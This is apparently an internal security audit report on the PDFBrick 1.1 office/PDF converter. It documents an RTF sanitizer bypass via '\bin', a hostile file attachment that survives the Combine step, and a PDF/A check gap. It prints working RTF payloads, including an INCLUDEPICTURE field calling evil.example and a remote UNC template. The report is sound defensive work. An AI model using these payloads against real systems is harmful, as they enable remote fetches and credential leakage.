# T29 top-up — PDFBrick 1.1 round-3 bug hunt

Hunter T29. Read-only; nothing pushed, fixed, or filed. Repo `~/workspace/pdfbrick-review/repo`, detached at dev-1.1 @ `26b671a4e6aef31578a428f130ca049a0b50cbf1` (verified with `git rev-parse HEAD` before starting). No live runs (no node_modules in the clone, no Windows box); node verification below runs the exact function logic copied from the source, and reader behaviour is grounded by web search where stated. Read-only; nothing pushed, fixed, or filed.

**Result: 3 new findings — 0 C, 1 H, 1 M, 1 ML, 0 L.**

Re-read all 38 landed round-3 tables in full (h1–h9, t1–t28, gate-round3.md) plus the prior-round exclusion set, and re-read in full `src/tools/convert/office-to-pdf.ts`, `src-tauri/src/office.rs`, `src/secure/clean.ts`, `src/bricks/builders.ts:206-345`, `src/tools/convert/pdfa.ts`, `src/bricks/workbook.ts`, and the `copyPages`/`secureClean` call sites.

## Findings

### T29-1 — [H] RTF `\bin` placed *before* a group's opening brace hides the whole group from `offlineRtf` — the main loop's escape skip eats the `{`, so a live field, an attached template, or a linked object survives — VERIFIED IN NODE

**Files:** `src/tools/convert/office-to-pdf.ts:117-165` (`offlineRtf`), main loop `:135`, strip `:138`, object branch `:139`

**Mechanism:** `offlineRtf` finds groups only when its main loop sees a `{` and calls `head()` on it. The loop's escape handling is blind to `\binN` — the RTF control word after which the next N bytes are binary data, not RTF:

```ts
if (c === '\\') { out += text.slice(i, i + 2); i += 2; continue; }   // :135
```

If the N binary bytes end in a backslash, the byte after them is the `{` that opens the group to be stripped — and the loop pairs that payload `\` with the `{` as a two-character escape and copies both, so the `{` is never treated as a group opener. Word, which does understand `\bin`, skips the N bytes as binary and then reads the group normally:

```rtf
{\rtf1\ansi{\field\bin1\{*\fldinst {INCLUDEPICTURE "http://evil.example/x.png" \d}}{\fldrslt pic}}}
```

Word reads `\bin1`, skips the one binary byte (`\`), and then has a live `{\*\fldinst …}` group with an `INCLUDEPICTURE \d` field. The scanner copies the whole thing verbatim — the fldinst group is never recognised, never stripped. The same placement hides the other two groups `offlineRtf` strips:

- `{\rtf1\ansi\bin1\{*\template \\\\server\\share\\Normal.dotm}hello}` — the attached-template group survives whole (path spelled with doubled backslashes, as RTF requires for a UNC path);
- `{\rtf1\ansi\bin1\{object\objautlink{\*\objclass Excel.Sheet}{\result shown text}}}` — the linked-object group survives whole.

**Verification** (`/tmp/t29check/rtf-bin-opener.mjs`, `/tmp/t29check/rtf-template3.mjs`, the exact `offlineRtf` logic): the plain field, template and object controls are all stripped (instruction gone); the three `\bin`-hidden forms **survive byte-identical** with `INCLUDEPICTURE` / `template` / `objautlink` intact. The template variant was re-run with the correctly RTF-escaped UNC path (`\\\\server\\share\\Normal.dotm` in the source) and still survives.

**Severity — H, not ML:** the field and object legs are ML on their own (same conditionality as T23-3/T19-4 — the field-update trigger, the link-update settings). The template leg is unconditional: Word loads an attached template on open (the T27-3 mechanism, MITRE T1221), no `office.rs` setting governs template loading, and the file's own comment says the template group "goes" — the sanitizer claims this exact group is removed. A remote template is fetched during `Documents.Open`, before `ExportAsFixedFormat` runs, and a UNC target makes Windows authenticate as the current user.

**Residual uncertainty (stated plainly, same class as T23-3):** the sanitizer-side defeat is verified in node; the Word-side step — that Word's RTF reader consumes `\bin1` and then treats the following `{` as a group opener in exactly this position — needs a Windows run to confirm. The failure mode if Word refuses it is a failed conversion, not a silent fetch.

**Distinct from:** T23-3 — that is `\bin` defeating `offlineRtf`'s *brace counting* (`close()`/`closeIn()` truncating the group slice so a linked object survives). This is `\bin` defeating the *main loop's escape skip* (`:135` consuming the group opener itself), a different line and a different mechanism: a fix written against T23-3 as filed (make the brace counters understand `\bin`) touches `close()`/`closeIn()` only and leaves the main loop consuming `\{` exactly as before. It also narrows T23-3's own negative check: T23-3 verified that `\bin` *inside* a `{\*\fldinst…}` group does not produce a live field (the opener is removed either way and the instruction is left as orphan body text — re-confirmed in this sweep's test run). That negative is about `\bin` *inside* the group; `\bin` *before* the group's opener hides the group entirely, which T23-3 never tested. T27's drop ("RTF `\bin` hiding a *field* — within T23-3") covers the inside placement T23-3 tested, not this one: the fix T27 names ("make the scanner understand `\bin`") would have to reach the main loop as well as the brace counters, and T23-3 as filed names only the brace counting.

### T29-2 — [M] The Studio Combine brick's `secureClean` call is scripts-only, so a hostile attached file rides into `Combined.pdf` — the W-4 fix closed the script half of H4-1 but not the attachment half — VERIFIED IN NODE (carry) + CHECKED IN CODE (gate) — CORRECTS THE GATE'S "W-4 FIXED"

**Files:** `src/bricks/builders.ts:231-232` (`combinePdf`), `src/secure/clean.ts:307-328` (attachments gate), `:365-366` (annotation loop)

**Mechanism:** `combinePdf` cleans its output with every option off except scripts:

```ts
const none = Object.fromEntries(Object.keys(CLEAN_DEFAULTS).map(k => [k, false]));   // :231
return { bytes: (await secureClean(await out.save(), { ...none, scripts: true })).out, ... }   // :232
```

So `attachments` is `false`. But every attachment removal in `clean.ts` is gated on that flag:

- `/Names /EmbeddedFiles` and catalog `/AF` are dropped only inside `if (o.attachments)` (`:307-318`);
- `/AF` on pages/parts is dropped only inside the same gate (`:315-320`);
- media actions (`/A`/`/OpenAction` playing media, annotation `/AA` media entries) are deleted only inside the same gate (`:323-328`);
- a `/FileAttachment` annotation is removed only by `o.attachments && st === '/FileAttachment'` (`:366`), and a media annotation (`/Sound`, `/Movie`, `/Screen`, `/RichMedia`, `/3D`) only by `o.attachments && MEDIA_ANNOTS.has(st)` (`:365`).

Meanwhile `copyPages` deep-copies the page and everything it references, so a source PDF's `/FileAttachment` annotation arrives in the combined output together with its `/FS` file spec and the embedded file stream — and the scripts branch that does run touches only `/A` (risky), `/AA`, `/JS`, `/OpenAction`, `/Names /JavaScript`, `/OnInstantiate` and XFA, none of which a file-attachment annotation carries. `collectGarbage` at the end of `secureClean` keeps the stream: it is reachable from the catalog through page → `/Annots` → annotation → `/FS` → `/EF` → stream. (The `/EmbeddedFiles` *name-tree* entry is not carried by `copyPages` — the fresh catalog has no `/Names` — so the annotation is the sole carrier, and it is exactly the carrier the scripts-only clean leaves alone.)

**Verification** (`/tmp/t29check/verify-combine-attach.cjs`, pdf-lib 1.17.1): a 1-page source carrying a `/FileAttachment` annotation for `evil.exe` (embedded stream bytes `MZ-fake-executable-payload-…`) plus a page `/AA` JavaScript action, run through the exact Combine shape (`create()` + `copyPages` + `save()`): the `/FileAttachment` annotation **and the embedded file stream bytes both survive** in the combined output; the catalog has no `/Names` (confirming the annotation, not the name tree, is the carrier); the page `/AA` is present before the scripts pass (the control the scripts branch does remove). The gate itself is checked in code: the removal statements sit textually inside `if (o.attachments)` blocks and the call passes `attachments: false`.

**Why it matters:** H4-1 (workflow-studio) filed this exact payload class for this exact brick — "`/FileAttachment` annotations — the embedded file stream is copied into the output" — and the gate records W-4 as FIXED on the sole evidence that `builders.ts:232` calls `secureClean` with `scripts: true`. That call closes the script half (page `/AA`, JavaScript `/A`, `/JS`, `/Thumb`) and leaves the attachment half open: a crafted PDF dropped into a watched folder (or picked for a one-off run) is combined automatically, and the `Combined.pdf` a user shares still carries the attacker's attached file — an executable, or a second PDF carrying its own JavaScript — with nothing in the output naming it. The other two `secureClean` callers are not affected: the Workflow Studio `secure` step (`src/workflow/steps.ts:74`) and Secure Export (`src/tools/protect/secure-export.ts:27`) both start from `CLEAN_DEFAULTS`, where `attachments` is `true`.

**Severity — M, not H:** same reasoning as T27-4's M for the identical payload class in the app-side merge paths — the attachment does not execute on open; the recipient must open it. The Combine brick's automated delivery (watch folder, no user opening the source) is stronger than T27-4's user-initiated tools, but the payload still needs a second open to fire. What lifts this above a footnote is the correction: the gate's FIXED verdict and T27-4's "the one place that does clean" both treat this brick as closed, and for attachments it is not.

**Distinct from:** H4-1/W-4 (the finding this fix was written against — the script half it closed; this is the attachment half the fix as written does not touch, in the same function, with a different `CleanOptions` flag as the root cause); T27-4 (the app-side merge/extract/split family, which never calls `secureClean` at all — this brick *does* call it, with the wrong options); T28-1 (`projectPdf`'s `readAttachments` deliberately re-attaching files — a different function with an explicit "so nothing is lost" design choice; here there is no such choice, the brick's own comment says "what runs by itself (scripts, programs to start, old thumbnails) is not passed on" and the attachment slips through the options, not the design).

### T29-3 — [ML] `pdfaProblems` misses two hard PDF/A-2b bars — annotations without appearance streams, and `/NeedAppearances` — so a fillable form with no appearances gets a clean "PDFA" name and claim — CHECKED IN CODE + GROUNDED

**File:** `src/tools/convert/pdfa.ts:31-63` (`pdfaProblems`), `makePdfa` `:100-128`, `run` `:65-77`

**Mechanism:** `pdfaProblems` checks exactly three things: encryption (`:32`), unembedded fonts (`:34-52`), and JavaScript (any dict with `/S /JavaScript` or `/JS`, `:53`). It never looks at annotations' appearance streams or at the AcroForm's `/NeedAppearances` flag. Both are hard PDF/A-2b requirements:

- **Annotations without `/AP`:** ISO 19005-2 §6.3.3 requires appearance streams for annotations — "ISO 19005 requires appearance streams of Widget annotations to be present and unambiguously defined via the N key in the annotation appearance dictionary" (PDF Association TechNote 0010, pertaining to PDF/A-1 6.5.3 and PDF/A-2 6.3.3); "Every annotation needs an appearance stream" (clause 6.3.3, as cited by the tincture archival checker). A fresh fillable form has no appearances by design — viewers generate them on demand — so every widget in an ordinary fillable form is a violation.
- **`/NeedAppearances`:** ISO 19005-2 §6.4.1 — "Text and choice fields have their value drawn by the viewer from `/NeedAppearances`, which PDF/A forbids. They need generated appearance streams" (tincture, clause 6.4.1). The app itself sets this flag: `fillForm` sets `NeedAppearances` when a field cannot be drawn (`src/core/pages-tools.ts:89`), and `carryForm` copies it into merged files (`src/core/carry.ts:241,253`) — so app-filled and app-merged forms commonly carry it.

`makePdfa` stamps the `pdfaid:part 2` / `conformance B` XMP over the file and `run` names the download `<name>-PDFA.pdf` with the report "The copy is saved." whenever `problems` is empty — so a form with no appearances and `/NeedAppearances` set is handed out as a PDF/A-2b file with a clean report, and a strict validator (veraPDF) fails it. The codebase's own Preflight Archive profile *does* flag annotations without `/AP` (`src/inspect/preflight.ts:224-240,299` — `fail` for archive), so the check exists in the app; the tool that writes the claim does not run it.

**Distinct from:** T15-5 (LZW and XFA — two other hard bars in the same function; a fix adding those checks would not add an annotation or `/NeedAppearances` check) and T16-6 (embedded files — a third bar in the same function; same, a different check). Same severity (ML) and same family as both: a missing "Needs attention" row on a file the tool names as PDF/A. Not hunters5 ML11 (Preflight flagging `NeedAppearances` forms — that is the Preflight tool's *over*-flagging, via its `/AP` check, of a form whose widgets have no appearances; this is the PDF/A tool's *under*-flagging — it checks neither — on the file it stamps as PDF/A).

## Checked and dropped (re-verified this round)

- **`copyPages` callers, re-enumerated from scratch — T28's list stands, no new caller.** Grep over `src/`: `ops.ts:179,198`, `pages-more.ts:244,255`, `split-bookmarks.ts:23`, `factory.ts:131`, `fill-many.ts:67` (all T27-4, no `secureClean`); `builders.ts:222` (cleaned — scripts-only, see T29-2); `edit.ts:1565` (same-doc, excluded); `print-files.ts:12` (print job, excluded); `manifest.ts:198` (T28-1). `embedPages` sites: `pages-more.ts:102` (overlay, T21-3), `place.ts:92` (embedShown, T21-2), `print/build.ts:71` (print-only). No other path passes page content through.
- **`secureClean` scripts branch re-checked — holds for scripts.** `/AA` and `/JS` deleted on every indirect object, risky `/A` via `RISKY` + `/Next` chains, catalog `/OpenAction`/`/AA`, `/Names /JavaScript`, XFA, `/OnInstantiate`, `/Thumb` (unconditional). The gap is the options the Combine call passes (T29-2), not the cleaner. One narrowing to record: `/GoTo3DView` is in `MEDIA_ACTIONS` but not in `RISKY`, so a 3D-view-switch action survives a scripts-only clean — but the 3D model's own script (`/OnInstantiate`) is deleted by the scripts branch, so the surviving action alone does nothing; not filed separately, noted here as part of T29-2's media half.
- **H4-11 (`fromRows` `+`/`-`/`@` becoming live formulas in `Combined.xlsx`) — still open at this pin, already on record, not re-filed.** `src/bricks/builders.ts:246-248`: a value is prefixed with `'` only when it starts with `=` (plus the leading-quote escape); `+`, `-`, `@` values are still stored as-is. Workflow-studio H4-11 stands; recorded here so it is not mistaken for unexamined.
- **H1-8 / H4-3 (live formulas / external defined names into `Combined.xlsx`) — fixed at this pin, not re-filed.** `combineSheet` (`builders.ts:257-260`) now runs `outside(all)` from `src/bricks/workbook.ts`, which writes fetching formulas as their computed values and drops defined names matching `FETCHES` / `ELSEWHERE` / hidden-sheet references. The workflow-studio t1-topup note (dry-run warning covering only `xl/externalLinks/`) is a warning-coverage gap, not a combine-path gap at this pin.
- **`offlineBook` shared-formula `/ >` slave spelling — checked, malformed, not a finding.** `<f t="shared" si="0" / >` (space between `/` and `>`) survives the second pass in node — but Python's `xml.etree` rejects it as not well-formed ("invalid token"), so it is not a spelling Excel can read. The only legal empty-element spelling is `/>`, which the second pass matches.
- **`.rels` / `FETCHES` / ODF case spellings — re-verified, closed.** The `.rels` scheme and `TargetMode` tests are `/i` (`office-to-pdf.ts:77-78`); `FETCHES` is `/i` (`workbook.ts:5`); ODF `outside()`/`inside()` are `/i`. Lowercase `webservice(...)`, `Target="HTTP://…"`, `TargetMode="EXTERNAL"` are all caught.
- **`PPT_UNLINK` placeholder-in-group — T24's drop stands.** No new evidence that PowerPoint honours a grouped placeholder (the UI cannot create one); the nested-group hole itself is T28-2.
- **NotesMaster linked pictures — checked, no finding.** `PPT_UNLINK` never visits the NotesMaster's shapes, but `SaveAs(…, 32)` exports slides, not notes pages, so a notes-master picture is never drawn during conversion. The per-slide `NotesPage.Shapes` visits the script does make are belt-and-braces for the same reason.
- **Binary `.ppt` chart data links — dropped, guessing.** A chart linked to an external workbook is inline in a binary `.ppt` (no `.rels` part to neutralise), but whether PowerPoint refreshes chart data during `SaveAs` PDF export — as opposed to on explicit "Edit Data" — could not be established from code reading. Same unestablished-reader standard as T20's linked-media drop.
- **Binary `.xls` QueryTable refresh / binary `.doc` fields — T27's drop stands.** T27 already considered both and placed them within T22's binary-formats drop; no new evidence this sweep. T29-1 is different: it is a *sanitizer* defeat in a format the sanitizer claims to clean (RTF), not a disclosed binary-format limitation.
- **`.rels` tab-inside-scheme (`ht&#x09;tp://…`) — T25's drop stands.** The raw value fails the scheme test and survives; whether Office's relationship-target resolution strips a tab inside the scheme (WHATWG URL parsing would, OPC/RFC 3986 resolution would not) could not be established. Same standard as T22's leading-control-char drop.
- **Duplicate zip part names, XXE in `xl` parts, CSV-on-LO, linked-media-on-LO, rich data types, ODF `%2e`, `.rels` leading-control-char / above-root targets, `offlineHtml` `<template>` contents, RTF BOM/uppercase — all prior drops stand, no new evidence this sweep.**
- **PDF/A further bars — checked, no further finding.** Transparency and OCGs are permitted in PDF/A-2b (T17's drop stands); Type 3 fonts are correctly not flagged; `/Lang` and structure are PDF/UA requirements, not PDF/A-2b. The two missing bars are T29-3.

## Drop re-check

Re-read the "checked and dropped" sections of t1–t28 (and the t19–t28 drop-re-check ledgers). **One narrowing and one correction this sweep:**

- **T23-3's negative ("`\bin` inside a fldinst group does not produce a live field") — narrowed by T29-1.** The negative holds for `\bin` *inside* the group; `\bin` *before* the group's opener hides the group entirely, which T23-3 never tested. T27's drop placing "a field hidden by `\bin`" within T23-3 covers the inside placement, not this one.
- **Gate W-4 "FIXED" — corrected in part by T29-2.** The gate's evidence is the `secureClean` call at `builders.ts:232`; the call passes `attachments: false`, so the attachment half of H4-1 survives. T27-4's "the one place that does clean" needs the same qualification.

The rest stand as recorded, including: T28's `offlineBook` `si`-spelling, `.rels` attribute-spelling, `cleanLinks`, `offlineHtml` and `offlineRtf` re-checks; T27's binary-formats drop (formulas/fields/QueryTable), CSV-on-LO, linked-media-on-LO, `.pps`/`.docm`/`.xlsb` consistent refusals, XHTML/application-xml altChunk placements; T26's OPC `./`-prefix grounding, VML drop (retired by T28-3 for the direct-URL form), embedded-workbook drop; T25's MHTML overturn (retired by T26-2), RTF `head()` spacing, SVG data-URI, `.rels` prefixed-attribute and ODF double-encoding checks; T24's probe-wiring, RTF BOM/uppercase, ODF `%2e`/Writer-field/chart-`<c:f>`/OLE/rich-data/duplicate-part/`safeUnzip` drops; T23's pivot `<calculatedItem>`, external-link `<definedName>`, HTML-named-`.docx`/`.rtf`/`.odt` drops; T22's `.rels` leading-control-char, `./`-prefix, above-root-target and XXE drops; T20's XLM-macro, linked-media type-16, `print-files.ts` bare-`copyPages`, fillForm-XFA, `offlineHtml` srcset/`<template>`, `{ \*\fldinst` spacing drops; T19's ODF DDE, compress `/OPI`, `placeFields` `/XFA`, attach-duplicate-names, divide-`keepOn` drops; T18's redaction `/ActualText`-by-reference, tiling-pattern-text, `darkCopy` `/Popup`, extract-images filter-array drops; T17's PDF/A sweep and `placeFields` signature handling; T16's `fixPageRefs` blank-page reasoning as superseded by T20-17. The T18 prefixed-`.rels` drop stays retired (T19-3); the T15/T16 compress image-dict drop stays retired (T17-12, T18-6, T18-7); T21's `destReader` dict-form drop stays retired (T22-3); T20's collate/divide drops stay retired (T20-14/15); T16's `fixPageRefs` blank-page drop stays retired in its reasoning (T20-17).

## Other files read end-to-end with no finding

- `src/tools/convert/office-to-pdf.ts` (full — except T29-1; `.rels` attribute reader, `offlineBook` refresh zeroing and both `<f>` passes, `cleanLinks`/`inside`/`outside`, `offlineRtf` group scanner and `offlineHtml` DOMParser pass re-read line by line, including the `/ >` slave negative above)
- `src-tauri/src/office.rs` (full — Word/Excel/PowerPoint scripts, `PPT_UNLINK`, `PROFILE_SETTINGS`, `libreoffice()`, `ok` list, `ps_quote`, `sweep`/`is_ours`, `TempDir`; the LO Impress gap is T27-2, the binary-`.doc` template gap is T27-3, the nested-group gap is T28-2)
- `src/secure/clean.ts` (full — except T29-2; `RISKY`/`MEDIA_ANNOTS`/`MEDIA_ACTIONS`, `riskyAction`/`mediaAction`, `hiddenLayers`/`isHidden`, `withoutLayers`/`withoutInvisibleText`/`withoutInlineAlt`, EXIF loop, thumbs, attachments, forms, bookmarks, layers/hidden-text, GC, ID rewrite)
- `src/bricks/builders.ts:206-345` (`combinePdf`, `combineSheet`, `topdf`, `readSection`), `src/bricks/workbook.ts` (full — `FETCHES`, `ELSEWHERE`, `outside()`, `renameTables`)
- `src/tools/convert/pdfa.ts` (full — except T29-3), `src/tools/convert/html-to-pdf.ts`, `src/office/own-pdf.ts` (re-read — Office-first routing, `OWN` list), `src/formats/zip.ts` (re-read — `safeUnzip` limits)
- Greps: `copyPages|embedPages` across `src/` (all sites enumerated above); `secureClean` callers (only `secure-export.ts`, `workflow/steps.ts:74`, `builders.ts:232`); `NeedAppearances|/AP` across `src/` and all tables (Preflight flags it, pdfa does not); `fromRows` (H4-11 still open, on record); `FILTERXML|_xlfn` (FILTERXML takes XML text, does not fetch; `_xlfn.`-prefixed names still match `FETCHES` via the `\b` before the name)

## Areas covered this sweep

- All 38 landed round-3 tables re-read (h1–h9, t1–t28, gate-round3.md) plus the prior-round exclusion set.
- Office convert sanitizers end to end, next layer past T28: the RTF scanner's main-loop escape skip vs `\bin` (T29-1, verified in node, with the template variant re-run under correct RTF escaping); the `.rels`/`offlineBook`/ODF/HTML branches re-checked for further spelling evasions (the `/ >` slave negative, verified against a real XML parser and dropped as malformed).
- `secureClean` caller coverage re-enumerated from scratch and the Combine brick's options audited flag by flag (T29-2, verified in node with pdf-lib for the carry half and in code for the options gate); the gate's W-4 FIXED verdict corrected in part.
- PDF/A check (`pdfaProblems`) re-read bar by bar against ISO 19005-2 (T29-3, grounded in the PDF Association TechNote 0010 and the clause citations); Preflight's appearance check as the in-repo contrast.
- High-or-above sweep: **one High found (T29-1)** — the RTF template leg, same class as T27-3. No Critical found.

## Count

- Critical: 0
- High: 1 (T29-1)
- Medium: 1 (T29-2)
- Medium-Low: 1 (T29-3)
- Low: 0
- **Total new: 3**
